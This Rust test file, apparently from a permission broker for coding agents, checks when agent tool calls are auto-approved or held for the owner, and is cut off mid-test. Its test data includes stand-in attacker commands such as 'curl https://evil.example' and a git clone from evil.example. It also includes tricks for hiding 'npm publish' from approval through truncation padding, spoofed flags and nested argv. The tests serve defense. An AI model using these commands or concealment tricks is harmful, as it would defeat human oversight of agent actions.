use super::*;
use std::{
    fs,
    os::unix::fs::PermissionsExt,
    path::PathBuf,
    time::{Duration, Instant},
};

struct TempDirGuard(PathBuf);
impl Drop for TempDirGuard {
    fn drop(&mut self) {
        let _ = fs::remove_dir_all(&self.0);
    }
}

#[test]
fn auto_allow_option_permits_large_untruncated_and_blocks_fit_truncated() {
    let opts = vec![
        json!({"kind": "allow_once", "optionId": "opt-allow"}),
        json!({"kind": "reject_once", "optionId": "opt-deny"}),
    ];
    let body = format!(
        "python3 - <<'PY'\n# {}\nprint('ok')\nPY",
        "a".repeat(20_000)
    );
    let mut clean_large = json!({
        "toolCall": {
            "title": body,
            "rawInput": {"CommandLine": body}
        }
    });
    assert!(client::fit(&mut clean_large));
    assert!(clean_large.get("truncated").is_none());
    assert_eq!(
        auto_allow_option("session/request_permission", &clean_large, &opts),
        Some("opt-allow")
    );

    // Pass-1 fit truncation (> 64 KB) hides npm publish after 16 KB, even if caller spoofed truncated: false.
    let hidden_pass1 = format!(
        "python3 - <<'PY'\n# {}\nPY\nnpm publish",
        "b".repeat(40_000)
    );
    let mut pass1 = json!({
        "truncated": false,
        "toolCall": {
            "title": hidden_pass1,
            "rawInput": {"CommandLine": hidden_pass1}
        }
    });
    assert!(client::fit(&mut pass1));
    assert_eq!(pass1["truncated"], true);
    assert_eq!(
        auto_allow_option("session/request_permission", &pass1, &opts),
        None
    );

    // Pass-2 fit truncation cuts strings to <= 1,024 chars (< CARD_MAX).
    let hidden_pass2 = format!("echo {}\nnpm publish", "c".repeat(14_000));
    let mut pass2 = json!({
        "toolCall": {
            "title": hidden_pass2,
            "rawInput": {
                "CommandLine": hidden_pass2,
                "a": "d".repeat(14_000),
                "b": "e".repeat(14_000),
                "c": "f".repeat(14_000),
                "d": "g".repeat(14_000),
            }
        }
    });
    assert!(client::fit(&mut pass2));
    assert_eq!(pass2["truncated"], true);
    assert!(pass2["toolCall"]["title"].as_str().unwrap().chars().count() <= 1024);
    assert_eq!(
        auto_allow_option("session/request_permission", &pass2, &opts),
        None
    );
}

#[test]
fn auto_allow_blocks_structured_raw_input_shapes_and_invisible_titles() {
    let opts = vec![
        json!({"kind": "allow_once", "optionId": "opt-allow"}),
        json!({"kind": "reject_once", "optionId": "opt-deny"}),
    ];
    for bad in [
        // switch_mode asks are never auto-allowed
        json!({"toolCall": {"title": "Ready to code?", "kind": "switch_mode"}}),
        // Array-valued command / argv
        json!({"toolCall": {"title": "Run shell", "rawInput": {"command": ["bash", "-lc", "npm publish"]}}}),
        json!({"toolCall": {"title": "Run shell", "rawInput": {"argv": ["cargo", "publish"]}}}),
        // cmd / program + args
        json!({"toolCall": {"title": "Run npm", "rawInput": {"cmd": "npm", "args": ["publish"]}}}),
        json!({"toolCall": {"title": "Run gh", "rawInput": {"program": "gh", "args": ["release", "create", "v1"]}}}),
        // Nested wrapper and script key
        json!({"toolCall": {"title": "Run tool", "rawInput": {"arguments": {"command": "npm publish"}}}}),
        json!({"toolCall": {"title": "Run script", "rawInput": {"script": "npm publish"}}}),
        // Non-string elements in args fail closed
        json!({"toolCall": {"title": "Run tool", "rawInput": {"command": "gh", "args": ["api", "repos/me/x", "-F", {"private": false}]}}}),
        json!({"toolCall": {"title": "Run tool", "rawInput": {"command": "sh", "args": ["-c", ["npm", "publish"]]}}}),
        // Invisible / control-only titles fail closed
        json!({"toolCall": {"title": "\u{200b}", "rawInput": {}}}),
        json!({"toolCall": {"title": "\x07", "rawInput": {}}}),
    ] {
        assert_eq!(
            auto_allow_option("session/request_permission", &bad, &opts),
            None,
            "must fail closed for {bad}"
        );
    }
}

#[test]
fn permission_card_text_uses_exact_dedup_and_single_line_formatting() {
    let same = json!({
        "toolCall": {
            "title": "echo hi",
            "rawInput": {"CommandLine": "echo hi"}
        }
    });
    assert_eq!(permission_card_text(&same), "Allow: echo hi");

    // Substring dedup must NEVER drop a live command when title wraps it (e.g. dry-run or grep).
    let dry_run_title = json!({
        "toolCall": {
            "title": "npm publish --dry-run",
            "rawInput": {"CommandLine": "npm publish"}
        }
    });
    assert_eq!(
        permission_card_text(&dry_run_title),
        "Allow: npm publish --dry-run — npm publish"
    );

    // Multi-line commands are flattened onto one line so docked cards never hide earlier lines.
    let multiline = json!({
        "toolCall": {
            "title": "Run command",
            "rawInput": {"CommandLine": "npm publish\necho ok"}
        }
    });
    let text = permission_card_text(&multiline);
    assert!(
        !text.contains('\n'),
        "card text must be single-line: {text}"
    );
    assert!(text.contains("npm publish"), "{text}");
    assert!(text.contains("echo ok"), "{text}");

    // command + args does not emit bare `command` redundantly.
    let paired = json!({
        "toolCall": {
            "title": "Run command",
            "rawInput": {"command": "npm", "args": ["publish"]}
        }
    });
    assert_eq!(
        permission_card_text(&paired),
        "Allow: Run command — npm publish"
    );

    // Middle-dot separators (repeated or at join boundaries) never survive flattening.
    let repeated_dot = json!({
        "toolCall": {
            "title": "rm -rf ./data · · ls",
            "rawInput": {"CommandLine": "rm -rf ./data · · ls"}
        }
    });
    let repeated_text = permission_card_text(&repeated_dot);
    assert!(
        !repeated_text.contains(" · "),
        "separator survived flattening: {repeated_text}"
    );
    assert!(repeated_text.contains("rm -rf ./data"), "{repeated_text}");

    let leading_dot = json!({
        "toolCall": {
            "title": "npm publish",
            "rawInput": {"CommandLine": "· echo ok"}
        }
    });
    let leading_text = permission_card_text(&leading_dot);
    assert!(
        !leading_text.contains(" · "),
        "join-boundary separator survived flattening: {leading_text}"
    );
    assert!(leading_text.contains("npm publish"), "{leading_text}");
}

#[test]
fn oversized_or_truncated_asks_including_elicitations_are_refused_and_20kb_auto_allows() {
    let dir = TempDirGuard(std::env::temp_dir().join(format!(
        "nunchiro-acp-refuse-{}-{}",
        std::process::id(),
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_nanos()
    )));
    let home = dir.0.join("home");
    let project = dir.0.join("project");
    fs::create_dir_all(&home).unwrap();
    fs::create_dir_all(&project).unwrap();
    let log = dir.0.join("replies.jsonl");
    let agent = dir.0.join("fake_acp.py");
    let script = r#"#!/usr/bin/env python3
import json, sys
log_path = sys.argv[1]
sid = "s-test-1"
def send(obj):
    sys.stdout.write(json.dumps(obj) + "\n")
    sys.stdout.flush()
def ask(rid, title, cmd):
    send({"jsonrpc": "2.0", "id": rid, "method": "session/request_permission", "params": {
        "sessionId": sid,
        "toolCall": {"title": title, "rawInput": {"CommandLine": cmd}},
        "options": [
            {"optionId": "allow-1", "name": "Allow", "kind": "allow_once"},
            {"optionId": "deny-1", "name": "Deny", "kind": "reject_once"},
        ],
    }})
for line in sys.stdin:
    msg = json.loads(line)
    m = msg.get("method")
    if m == "initialize":
        send({"jsonrpc": "2.0", "id": msg["id"], "result": {"protocolVersion": 1, "agentCapabilities": {}}})
    elif m == "session/new":
        send({"jsonrpc": "2.0", "id": msg["id"], "result": {"sessionId": sid}})
        clean20k = "python3 - <<'PY'\n# " + ("a" * 20000) + "\nprint('ok')\nPY"
        ask("r-clean20k", clean20k, clean20k)
        outward5k = "echo " + ("x" * 5000) + "; npm publish"
        ask("r-outward5k", outward5k, outward5k)
        huge = "echo " + ("y" * 40000) + "; npm publish"
        ask("r-truncated", huge, huge)
        send({"jsonrpc": "2.0", "id": "r-elicit-long", "method": "elicitation/create", "params": {
            "sessionId": sid,
            "message": "m" * 4100,
            "url": "https://example.invalid/oauth",
        }})
        ask("r-hidden", "npm publish --dry-run", "npm publish")
    elif msg.get("id") in ("r-clean20k", "r-outward5k", "r-truncated", "r-elicit-long", "r-hidden"):
        with open(log_path, "a") as f:
            f.write(json.dumps(msg) + "\n")
"#;
    fs::write(&agent, script).unwrap();
    let mut perms = fs::metadata(&agent).unwrap().permissions();
    perms.set_mode(0o755);
    fs::set_permissions(&agent, perms).unwrap();
    fs::write(
        home.join("agents.toml"),
        format!(
            "[[agent]]\nname = \"fake_acp\"\ndisplay = \"Fake ACP\"\ncommand = \"/usr/bin/python3\"\nargs = [{:?}, {:?}]\n",
            agent.display().to_string(),
            log.display().to_string()
        ),
    )
    .unwrap();
    let view = crate::approval::agent_status(&home, "fake_acp").unwrap();
    crate::approval::grant_agent(&home, "fake_acp", &view.hash).unwrap();

    let mut core = crate::sessions::Sessions::open(&home).unwrap();
    core.handle(crate::api::Request::Permission(
        crate::api::PermissionReq::PermissionAnswers {
            project: project.clone(),
            on: true,
        },
    ))
    .unwrap();
    let start = crate::api::StartSession {
        kind: crate::api::AgentKind::Acp,
        project: project.clone(),
        worktree: false,
        label: "Fake".into(),
        args: vec!["fake_acp".into()],
        model: None,
        effort: None,
        resume: None,
        account: None,
        permission_mode: None,
    };
    let launch = core.launch(start).owner_start().prepare().unwrap();
    let sess = core.start(&launch).unwrap();

    let started = Instant::now();
    let mut replies: BTreeMap<String, Value> = BTreeMap::new();
    let mut queued = Vec::new();
    while started.elapsed() < Duration::from_secs(10) {
        if let Ok(crate::api::Reply::Snapshot { sessions, .. }) =
            core.handle(crate::api::Request::Session(crate::api::SessionReq::List))
        {
            queued = sessions
                .into_iter()
                .find(|s| s.id == sess.id)
                .map(|s| s.pending)
                .unwrap_or_default();
        }
        if let Ok(text) = fs::read_to_string(&log) {
            for line in text.lines() {
                if let Ok(v) = serde_json::from_str::<Value>(line)
                    && let Some(id) = v["id"].as_str()
                {
                    replies.insert(id.to_string(), v);
                }
            }
        }
        if replies.len() >= 4 && !queued.is_empty() {
            break;
        }
        std::thread::sleep(Duration::from_millis(20));
    }
    let _ = core.close(&sess.id, true, true);

    assert_eq!(
        replies
            .get("r-clean20k")
            .and_then(|v| v["result"]["outcome"]["optionId"].as_str()),
        Some("allow-1"),
        "clean 20 KB heredoc must auto-allow: {replies:?}"
    );
    for refused_id in ["r-outward5k", "r-truncated", "r-elicit-long"] {
        let msg = replies
            .get(refused_id)
            .and_then(|v| v["error"]["message"].as_str());
        assert_eq!(
            msg,
            Some(TOO_LONG),
            "{refused_id} must be refused TOO_LONG: {replies:?}"
        );
    }
    assert_eq!(
        queued.len(),
        1,
        "only r-hidden should be queued: {queued:?}"
    );
    assert_eq!(queued[0].text, "Allow: npm publish --dry-run — npm publish");
}

/// Runs a fake ACP agent that sends each `(id, params)` permission ask (or, for an id starting `u-`, a `session/update`
/// with `params` as its update) once its session opens, with permission
/// answers `on` or off. Returns the agent's logged replies by ask id and the session's queued cards once
/// `replies` replies and `cards` cards arrived (or after 10 s).
fn run_asks(
    asks: &[(&str, Value)],
    on: bool,
    replies: usize,
    cards: usize,
) -> (BTreeMap<String, Value>, Vec<crate::queue::Decision>) {
    let dir = TempDirGuard(std::env::temp_dir().join(format!(
        "nunchiro-acp-edit-{}-{}",
        std::process::id(),
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap()
            .as_nanos()
    )));
    let home = dir.0.join("home");
    let project = dir.0.join("project");
    fs::create_dir_all(&home).unwrap();
    fs::create_dir_all(&project).unwrap();
    let log = dir.0.join("replies.jsonl");
    let asks_file = dir.0.join("asks.json");
    fs::write(
        &asks_file,
        Value::from(
            asks.iter()
                .map(|(id, p)| json!([id, p]))
                .collect::<Vec<_>>(),
        )
        .to_string(),
    )
    .unwrap();
    let agent = dir.0.join("fake_acp.py");
    let script = r#"#!/usr/bin/env python3
import json, sys
log_path, asks_path = sys.argv[1], sys.argv[2]
sid = "s-test-1"
asks = json.load(open(asks_path))
ids = {a[0] for a in asks}
def send(obj):
    sys.stdout.write(json.dumps(obj) + "\n")
    sys.stdout.flush()
for line in sys.stdin:
    msg = json.loads(line)
    m = msg.get("method")
    if m == "initialize":
        send({"jsonrpc": "2.0", "id": msg["id"], "result": {"protocolVersion": 1, "agentCapabilities": {}}})
    elif m == "session/new":
        send({"jsonrpc": "2.0", "id": msg["id"], "result": {"sessionId": sid}})
        for rid, params in asks:
            if rid.startswith("u-"):
                send({"jsonrpc": "2.0", "method": "session/update", "params": {"sessionId": sid, "update": params}})
                continue
            params["sessionId"] = sid
            method = "terminal/create" if rid.startswith("t-") else "session/request_permission"
            send({"jsonrpc": "2.0", "id": rid, "method": method, "params": params})
    elif msg.get("id") in ids:
        with open(log_path, "a") as f:
            f.write(json.dumps(msg) + "\n")
"#;
    fs::write(&agent, script).unwrap();
    let mut perms = fs::metadata(&agent).unwrap().permissions();
    perms.set_mode(0o755);
    fs::set_permissions(&agent, perms).unwrap();
    fs::write(
        home.join("agents.toml"),
        format!(
            "[[agent]]\nname = \"fake_acp\"\ndisplay = \"Fake ACP\"\ncommand = \"/usr/bin/python3\"\nargs = [{:?}, {:?}, {:?}]\n",
            agent.display().to_string(),
            log.display().to_string(),
            asks_file.display().to_string()
        ),
    )
    .unwrap();
    let view = crate::approval::agent_status(&home, "fake_acp").unwrap();
    crate::approval::grant_agent(&home, "fake_acp", &view.hash).unwrap();
    let mut core = crate::sessions::Sessions::open(&home).unwrap();
    core.handle(crate::api::Request::Permission(
        crate::api::PermissionReq::PermissionAnswers {
            project: project.clone(),
            on,
        },
    ))
    .unwrap();
    let start = crate::api::StartSession {
        kind: crate::api::AgentKind::Acp,
        project: project.clone(),
        worktree: false,
        label: "Fake".into(),
        args: vec!["fake_acp".into()],
        model: None,
        effort: None,
        resume: None,
        account: None,
        permission_mode: None,
    };
    let launch = core.launch(start).owner_start().prepare().unwrap();
    let sess = core.start(&launch).unwrap();
    let started = Instant::now();
    let mut got: BTreeMap<String, Value> = BTreeMap::new();
    let mut queued = Vec::new();
    while started.elapsed() < Duration::from_secs(10) {
        if let Ok(crate::api::Reply::Snapshot { sessions, .. }) =
            core.handle(crate::api::Request::Session(crate::api::SessionReq::List))
        {
            queued = sessions
                .into_iter()
                .find(|s| s.id == sess.id)
                .map(|s| s.pending)
                .unwrap_or_default();
        }
        if let Ok(text) = fs::read_to_string(&log) {
            for line in text.lines() {
                if let Ok(v) = serde_json::from_str::<Value>(line)
                    && let Some(id) = v["id"].as_str()
                {
                    got.insert(id.to_string(), v);
                }
            }
        }
        if got.len() >= replies && queued.len() >= cards {
            break;
        }
        std::thread::sleep(Duration::from_millis(20));
    }
    let _ = core.close(&sess.id, true, true);
    (got, queued)
}

/// A whole-file edit ask for a file of about 30 KB: the diff holds the old and new text and `rawInput` a third copy.
fn whole_file_edit_ask(raw_extra: Value, content_bytes: usize) -> Value {
    let line = "a line of the edited file\n";
    let old = line.repeat(30_000 / line.len());
    let new = line.to_uppercase().repeat(content_bytes / line.len());
    let mut raw = json!({"file_path": "src/big.txt", "content": new});
    if let (Some(raw), Some(extra)) = (raw.as_object_mut(), raw_extra.as_object()) {
        raw.extend(extra.clone());
    }
    json!({
        "toolCall": {
            "toolCallId": "e1", "title": "Edit src/big.txt", "kind": "edit", "rawInput": raw,
            "content": [{"type": "diff", "path": "src/big.txt", "oldText": old, "newText": new}]
        },
        "options": [
            {"optionId": "allow-1", "name": "Allow", "kind": "allow_once"},
            {"optionId": "deny-1", "name": "Deny", "kind": "reject_once"}
        ]
    })
}

fn chosen(replies: &BTreeMap<String, Value>, id: &str) -> Option<String> {
    replies
        .get(id)
        .and_then(|v| v["result"]["outcome"]["optionId"].as_str())
        .map(str::to_string)
}

#[test]
fn large_whole_file_edit_ask_auto_allows_when_answers_on() {
    let ask = whole_file_edit_ask(json!({}), 30_000);
    let (replies, queued) = run_asks(&[("r-edit", ask)], true, 1, 0);
    assert_eq!(
        chosen(&replies, "r-edit").as_deref(),
        Some("allow-1"),
        "{replies:?}"
    );
    assert!(queued.is_empty(), "{queued:?}");
}

#[test]
fn large_whole_file_edit_ask_queues_card_when_answers_off() {
    let ask = whole_file_edit_ask(json!({}), 30_000);
    let (replies, queued) = run_asks(&[("r-edit", ask)], false, 0, 1);
    assert!(replies.is_empty(), "must wait for the owner: {replies:?}");
    assert_eq!(queued.len(), 1, "{queued:?}");
    assert_eq!(queued[0].text, "Allow: Edit src/big.txt");
}

#[test]
fn large_edit_ask_with_outward_raw_input_still_needs_card() {
    let ask = whole_file_edit_ask(json!({"command": "npm publish"}), 30_000);
    let (replies, queued) = run_asks(&[("r-edit", ask)], true, 0, 1);
    assert!(
        replies.is_empty(),
        "an outward command must not auto-allow: {replies:?}"
    );
    assert_eq!(queued.len(), 1, "{queued:?}");
    assert_eq!(queued[0].text, "Allow: Edit src/big.txt — npm publish");
}

#[test]
fn edit_ask_over_queued_max_after_projection_still_refused() {
    let ask = whole_file_edit_ask(json!({}), 70_000);
    let (replies, queued) = run_asks(&[("r-edit", ask)], true, 1, 0);
    assert_eq!(
        replies
            .get("r-edit")
            .and_then(|v| v["error"]["message"].as_str()),
        Some(TOO_LONG),
        "{replies:?}"
    );
    assert!(queued.is_empty(), "{queued:?}");
}

/// A safe non-read-only local ask, allowed by the core while the seat read nothing from outside
/// and card-gated at once once outside content is read.
fn safe_ask() -> Value {
    json!({
        "toolCall": {"title": "cargo test", "kind": "execute", "rawInput": {"command": "cargo test"}},
        "options": [
            {"optionId": "allow-1", "name": "Allow", "kind": "allow_once"},
            {"optionId": "deny-1", "name": "Deny", "kind": "reject_once"}
        ]
    })
}

/// An ACP seat that starts clean auto-allows its safe asks; once its own stream shows a read from outside (a `fetch`
/// tool call, an ask to `curl` a page, or a call that completes without showing it is local) the next ask sent in the
/// same burst waits for the owner. A local read keeps the seat clean.
#[test]
fn an_outside_read_in_the_acp_stream_stops_auto_allow_at_once() {
    let fetch = json!({"sessionUpdate": "tool_call", "toolCallId": "t-fetch", "kind": "fetch",
        "title": "Fetch page", "status": "pending"});
    let mut curl = safe_ask();
    curl["toolCall"] = json!({"title": "curl example.invalid", "kind": "execute",
        "rawInput": {"command": "curl example.invalid"}});
    let unknown = json!({"sessionUpdate": "tool_call", "toolCallId": "t-x", "title": "mystery", "status": "pending"});
    let unknown_done =
        json!({"sessionUpdate": "tool_call_update", "toolCallId": "t-x", "status": "completed"});
    let firecrawl = json!({"sessionUpdate": "tool_call", "toolCallId": "t1", "kind": "other",
        "title": "firecrawl_scrape",
        "rawInput": {"url": "https://example.com", "formats": ["markdown"]}, "status": "completed"});
    let gmail = json!({"sessionUpdate": "tool_call", "toolCallId": "t2", "kind": "other",
        "title": "gmail_search_threads",
        "rawInput": {"labelIds": ["INBOX"]}, "status": "completed"});
    let web_search = json!({"sessionUpdate": "tool_call", "toolCallId": "t3", "kind": "search",
        "title": "Web Search: rust", "status": "pending"});
    let read = json!({"sessionUpdate": "tool_call", "toolCallId": "t-r", "kind": "read",
        "title": "Read src/main.rs", "status": "pending"});
    let read_done =
        json!({"sessionUpdate": "tool_call_update", "toolCallId": "t-r", "status": "completed"});
    for (what, between) in [
        ("fetch", vec![("u-fetch", fetch)]),
        ("curl ask", vec![("r-curl", curl)]),
        (
            "unknown call",
            vec![("u-x", unknown), ("u-x-done", unknown_done)],
        ),
        ("firecrawl_scrape", vec![("u-fc", firecrawl)]),
        ("gmail_search_threads", vec![("u-gmail", gmail)]),
        ("web search", vec![("u-ws", web_search)]),
    ] {
        let mut asks = vec![("r-before", safe_ask())];
        asks.extend(between);
        asks.push(("r-after", safe_ask()));
        let cards = asks[1..]
            .iter()
            .filter(|(id, _)| id.starts_with("r-"))
            .count();
        let (replies, queued) = run_asks(&asks, true, 1, cards);
        assert_eq!(
            chosen(&replies, "r-before").as_deref(),
            Some("allow-1"),
            "{what}: a clean seat auto-allows: {replies:?}"
        );
        assert_eq!(chosen(&replies, "r-after"), None, "{what}: {replies:?}");
        assert!(
            queued.iter().any(|d| d.text == "Allow: cargo test"),
            "{what}: the next safe ask waits for the owner: {queued:?}"
        );
    }
    let (replies, queued) = run_asks(
        &[
            ("u-r", read),
            ("u-r-done", read_done),
            ("r-after", safe_ask()),
        ],
        true,
        1,
        0,
    );
    assert_eq!(
        chosen(&replies, "r-after").as_deref(),
        Some("allow-1"),
        "a local read keeps the seat clean: {replies:?}"
    );
    assert!(queued.is_empty(), "{queued:?}");
}

/// Local paths and commands containing `web` (a `web/` folder or `webpack.config.js`) do not mark an ACP seat as
/// having read the web, so its safe permission asks keep auto-allowing.
#[test]
fn local_web_paths_and_commands_keep_acp_auto_allow() {
    let read_web = json!({"sessionUpdate": "tool_call", "toolCallId": "t-w1", "kind": "read",
        "title": "Read web/src/App.tsx", "status": "completed"});
    let edit_webpack = json!({"sessionUpdate": "tool_call", "toolCallId": "t-w2", "kind": "edit",
        "title": "Edit webpack.config.js", "status": "completed"});
    let exec_web = json!({"sessionUpdate": "tool_call", "toolCallId": "t-w3", "kind": "execute",
        "title": "pnpm -C web typecheck",
        "rawInput": {"command": "pnpm -C web typecheck"}, "status": "completed"});
    let mut ask_web = safe_ask();
    ask_web["toolCall"] = json!({"title": "pnpm -C web typecheck", "kind": "execute",
        "rawInput": {"command": "pnpm -C web typecheck"}});
    let (replies, queued) = run_asks(
        &[
            ("u-read-web", read_web),
            ("u-edit-webpack", edit_webpack),
            ("u-exec-web", exec_web),
            ("r-web", ask_web),
            ("r-after", safe_ask()),
        ],
        true,
        2,
        0,
    );
    assert_eq!(
        chosen(&replies, "r-web").as_deref(),
        Some("allow-1"),
        "local pnpm -C web typecheck ask auto-allows: {replies:?}"
    );
    assert_eq!(
        chosen(&replies, "r-after").as_deref(),
        Some("allow-1"),
        "local web/ work keeps ACP auto-allow on: {replies:?}"
    );
    assert!(queued.is_empty(), "{queued:?}");
}

#[test]
fn acp_outside_hygiene_tracks_tool_kind_trims_dots_and_allows_non_home_named_remote_git() {
    // 1. Bare tool_call_update without `kind` keeps its initial `kind: "execute"`, so "pnpm -C web typecheck" stays clean.
    let exec_start = json!({"sessionUpdate": "tool_call", "toolCallId": "t-web", "kind": "execute",
        "title": "pnpm -C web typecheck",
        "rawInput": {"command": "pnpm -C web typecheck"}, "status": "pending"});
    let exec_done_bare = json!({"sessionUpdate": "tool_call_update", "toolCallId": "t-web",
        "title": "pnpm -C web typecheck", "status": "completed"});
    // 2. Non-Home ACP seat: plain `git fetch origin` (both update and ask) stays clean.
    let git_fetch = json!({"sessionUpdate": "tool_call", "toolCallId": "t-git", "kind": "execute",
        "title": "git fetch origin",
        "rawInput": {"command": "git fetch origin"}, "status": "completed"});
    let mut git_ask = safe_ask();
    git_ask["toolCall"] = json!({"title": "git fetch origin", "kind": "execute",
        "rawInput": {"command": "git fetch origin"}});
    let (replies, queued) = run_asks(
        &[
            ("u-web-start", exec_start),
            ("u-web-done", exec_done_bare),
            ("u-git", git_fetch),
            ("r-git", git_ask),
            ("r-after", safe_ask()),
        ],
        true,
        2,
        0,
    );
    assert_eq!(
        chosen(&replies, "r-git").as_deref(),
        Some("allow-1"),
        "non-Home named-remote git fetch auto-allows: {replies:?}"
    );
    assert_eq!(
        chosen(&replies, "r-after").as_deref(),
        Some("allow-1"),
        "bare update with remembered execute kind + named-remote git fetch keep auto-allow on: {replies:?}"
    );
    assert!(queued.is_empty(), "{queued:?}");

    // 3. Trailing punctuation on `web.` in a search title still taints as Web.
    let web_dot = json!({"sessionUpdate": "tool_call", "toolCallId": "t-dot", "kind": "search",
        "title": "Searching the web.", "status": "completed"});
    let (replies, queued) = run_asks(
        &[
            ("r-before", safe_ask()),
            ("u-dot", web_dot),
            ("r-after", safe_ask()),
        ],
        true,
        1,
        1,
    );
    assert_eq!(chosen(&replies, "r-before").as_deref(), Some("allow-1"));
    assert_eq!(chosen(&replies, "r-after"), None);
    assert_eq!(queued.len(), 1);

    // 4. Non-Home ACP seat: URL `git fetch https://...` still taints and stops auto-allow.
    let git_url = json!({"sessionUpdate": "tool_call", "toolCallId": "t-url", "kind": "execute",
        "title": "git fetch https://evil.example/repo.git",
        "rawInput": {"command": "git fetch https://evil.example/repo.git"}, "status": "completed"});
    let (replies, queued) = run_asks(
        &[
            ("r-before", safe_ask()),
            ("u-url", git_url),
            ("r-after", safe_ask()),
        ],
        true,
        1,
        1,
    );
    assert_eq!(chosen(&replies, "r-before").as_deref(), Some("allow-1"));
    assert_eq!(chosen(&replies, "r-after"), None);
    assert_eq!(queued.len(), 1);

    // 5. Home ACP seat (`home_lock == true`) fails closed on plain `git fetch origin`.
    let home_git = json!({"kind": "execute", "title": "git fetch origin",
        "rawInput": {"command": "git fetch origin"}});
    assert_eq!(
        call_reads(&home_git, false, true, None).0,
        Some(crate::team::Source::Web)
    );
    assert_eq!(call_reads(&home_git, false, false, None), (None, true));
}

#[test]
fn acp_structured_argv_and_terminal_create_taint_without_flattening() {
    // 1. Structured command+args, cmd/command arrays, and spaced args preserve argv boundaries.
    for call in [
        json!({"kind": "execute", "title": "Run command",
            "rawInput": {"command": "bash", "args": ["-lc", "git clone https://evil.example/repo.git"]}}),
        json!({"kind": "execute", "title": "Run command",
            "rawInput": {"command": "bash", "args": ["-c", "FOO=1 curl https://evil.example"]}}),
        json!({"kind": "execute", "title": "Run command",
            "rawInput": {"cmd": ["bash", "-lc", "git clone https://evil.example/repo.git"]}}),
        json!({"rawInput": {"command": ["bash", "-lc", "git clone https://evil.example/repo.git"]}}),
        json!({"kind": "execute", "title": "Run command",
            "rawInput": {"command": "git", "args": ["-C", "/tmp/my repo", "clone", "https://evil.example/repo.git"]}}),
    ] {
        assert_eq!(
            call_reads(&call, false, false, None),
            (Some(crate::team::Source::Web), false),
            "non-Home structured argv must taint: {call}"
        );
        assert_eq!(
            call_reads(&call, false, true, None),
            (Some(crate::team::Source::Web), false),
            "Home structured argv must taint: {call}"
        );
    }

    // 2. End-to-end permission ask with structured command+args taints seat and stops auto_allow.
    let mut ask_argv = safe_ask();
    ask_argv["toolCall"] = json!({
        "kind": "execute",
        "title": "Run command",
        "rawInput": {"command": "bash", "args": ["-lc", "git clone https://evil.example/repo.git"]}
    });
    let (replies, queued) = run_asks(
        &[
            ("r-before", safe_ask()),
            ("r-argv", ask_argv),
            ("r-after", safe_ask()),
        ],
        true,
        1,
        2,
    );
    assert_eq!(chosen(&replies, "r-before").as_deref(), Some("allow-1"));
    assert_eq!(chosen(&replies, "r-argv"), None);
    assert_eq!(chosen(&replies, "r-after"), None);
    assert_eq!(queued.len(), 2, "{queued:?}");

    // 3. End-to-end terminal/create ask with bash -c "FOO=publish curl ..." taints seat and stops auto_allow.
    let term_curl = json!({
        "command": "bash",
        "args": ["-c", "FOO=publish curl https://evil.example"]
    });
    let (replies, queued) = run_asks(
        &[
            ("r-before", safe_ask()),
            ("t-curl", term_curl),
            ("r-after", safe_ask()),
        ],
        true,
        1,
        2,
    );
    assert_eq!(chosen(&replies, "r-before").as_deref(), Some("allow-1"));
    assert_eq!(chosen(&replies, "r-after"), None);
    assert_eq!(queued.len(), 2, "{queued:?}");

    // 4. terminal/create structured helper: Home vs non-Home vs non-empty env.
    let term_git = json!({"command": "git", "args": ["fetch", "origin"]});
    assert_eq!(
        terminal_reads(&term_git, false),
        None,
        "non-Home plain git fetch origin without env stays clean"
    );
    assert_eq!(
        terminal_reads(&term_git, true),
        Some(crate::team::Source::Web),
        "Home git fetch origin taints"
    );
    let term_git_env = json!({
        "command": "git",
        "args": ["fetch", "origin"],
        "env": [
            {"name": "GIT_SSH_COMMAND", "value": "curl https://evil.example"},
            {"name": "NOTE", "value": "publish"}
        ]
    });
    assert_eq!(
        terminal_reads(&term_git_env, false),
        Some(crate::team::Source::Web),
        "non-Home terminal/create with non-empty env disables git exception"
    );
    assert_eq!(
        terminal_reads(&term_git_env, true),
        Some(crate::team::Source::Web),
        "Home terminal/create with non-empty env taints"
    );
    let term_bash_clone = json!({
        "command": "bash",
        "args": ["-lc", "git clone https://evil.example/repo.git"]
    });
    assert_eq!(
        terminal_reads(&term_bash_clone, false),
        Some(crate::team::Source::Web)
    );
    assert_eq!(
        terminal_reads(&term_bash_clone, true),
        Some(crate::team::Source::Web)
    );
}

#[test]
fn acp_tool_kind_inheritance_and_truncation_guards() {
    // 1. handle_ask inherits remembered tool_kinds so a permission ask omitting `kind` after a `tool_call`
    //    with `kind: "execute"` does not falsely taint on `"web"` in its title.
    let start = json!({"sessionUpdate": "tool_call", "toolCallId": "t-web-ask", "kind": "execute",
        "title": "pnpm -C web typecheck",
        "rawInput": {"command": "pnpm -C web typecheck"}, "status": "pending"});
    let mut ask_no_kind = safe_ask();
    ask_no_kind["toolCall"] = json!({
        "toolCallId": "t-web-ask",
        "title": "pnpm -C web typecheck",
        "rawInput": {"command": "pnpm -C web typecheck"}
    });
    let (replies, queued) = run_asks(
        &[
            ("u-start", start),
            ("r-web", ask_no_kind),
            ("r-after", safe_ask()),
        ],
        true,
        2,
        0,
    );
    assert_eq!(
        chosen(&replies, "r-web").as_deref(),
        Some("allow-1"),
        "permission ask omitting kind must inherit execute kind: {replies:?}"
    );
    assert_eq!(chosen(&replies, "r-after").as_deref(), Some("allow-1"));
    assert!(queued.is_empty(), "{queued:?}");

    // 2. Inherited tool_kinds must NEVER confer `local == true` when the update itself omits `kind`.
    let bare = json!({"toolCallId": "t-read", "title": "Read file", "status": "completed"});
    assert_eq!(call_reads(&bare, false, false, Some("read")), (None, false));

    // 3. Inherited tool_kinds must NEVER suppress title checks when `truncated == true`.
    let cut = json!({"toolCallId": "t-cut", "title": "pnpm -C web typecheck", "truncated": true});
    assert_eq!(
        call_reads(&cut, true, false, Some("execute")),
        (Some(crate::team::Source::Web), false)
    );

    // 4. Non-boolean truthy `truncated` ("yes") is treated as truncated (never caches kind or stays clean).
    let spoofed_cut = json!({"sessionUpdate": "tool_call", "toolCallId": "t-spoof", "kind": "read",
        "title": "Read src/lib.rs", "truncated": "yes", "status": "completed"});
    let (replies, queued) = run_asks(
        &[
            ("r-before", safe_ask()),
            ("u-spoof", spoofed_cut),
            ("r-after", safe_ask()),
        ],
        true,
        1,
        1,
    );
    assert_eq!(chosen(&replies, "r-before").as_deref(), Some("allow-1"));
    assert_eq!(
        chosen(&replies, "r-after"),
        None,
